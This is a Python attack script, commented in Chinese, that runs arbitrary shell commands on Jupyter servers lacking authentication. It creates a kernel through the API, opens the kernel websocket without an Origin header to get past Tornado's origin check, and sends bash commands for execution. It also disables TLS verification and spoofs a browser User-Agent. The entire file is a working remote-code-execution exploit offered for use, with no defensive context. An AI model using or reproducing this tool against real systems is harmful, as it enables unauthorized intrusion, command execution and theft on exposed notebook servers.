#!/usr/bin/env python3
"""Jupyter 无鉴权 kernel 命令执行（Tornado，suppress_origin 版）。

关键点: websocket-client 必须 suppress_origin=True。带 Origin 头会被 Tornado 的
origin 校验 403；不传 Origin 反而握手 101。

用法:
    python3 jupyter_gexec.py http://IP:PORT "id; hostname"
"""
import sys, json, time, uuid, ssl
import requests
import websocket

requests.packages.urllib3.disable_warnings()
UA = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Chrome/120"}


def jexec(base, cmd, wait=2.0, recv_to=6.0):
    base = base.rstrip("/")
    s = requests.Session()
    s.verify = False
    s.get(base + "/", headers=UA, timeout=8)          # 拿 _xsrf cookie
    kr = s.post(base + "/api/kernels", json={},
                headers={**UA, "Content-Type": "application/json"}, timeout=10)
    if kr.status_code not in (200, 201):
        return {"err": f"create_{kr.status_code}", "body": kr.text[:150]}
    kid = kr.json()["id"]
    ws_url = (base.replace("https://", "wss://").replace("http://", "ws://")
              + f"/api/kernels/{kid}/channels?session_id={uuid.uuid4()}")
    ws = websocket.create_connection(
        ws_url, timeout=12,
        sslopt={"cert_reqs": ssl.CERT_NONE},
        suppress_origin=True,
        header=["User-Agent: Mozilla/5.0"],
    )
    time.sleep(wait)  # 等 kernel ready
    code = (
        "import subprocess as sp\n"
        f"r=sp.run(['bash','-c',{json.dumps(cmd)}],capture_output=True,text=True)\n"
        "print('OUT>>'+r.stdout+r.stderr)\n"
    )
    msg = {
        "header": {"msg_id": str(uuid.uuid4()), "username": "u",
                   "session": str(uuid.uuid4()), "msg_type": "execute_request",
                   "version": "5.3"},
        "parent_header": {}, "metadata": {}, "channel": "shell", "buffers": [],
        "content": {"code": code, "silent": False, "store_history": False,
                    "user_expressions": {}, "allow_stdin": False},
    }
    ws.send(json.dumps(msg))
    out, t0 = [], time.time()
    ws.settimeout(recv_to)
    while time.time() - t0 < 25:
        try:
            m = json.loads(ws.recv())
        except Exception:
            break
        mt = (m.get("header") or {}).get("msg_type")
        if mt == "stream":
            out.append((m.get("content") or {}).get("text", ""))
        if mt == "execute_reply":
            break
    ws.close()
    return {"kid": kid, "out": "".join(out)[:4000]}


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(1)
    print(json.dumps(jexec(sys.argv[1], " ".join(sys.argv[2:])), ensure_ascii=False))
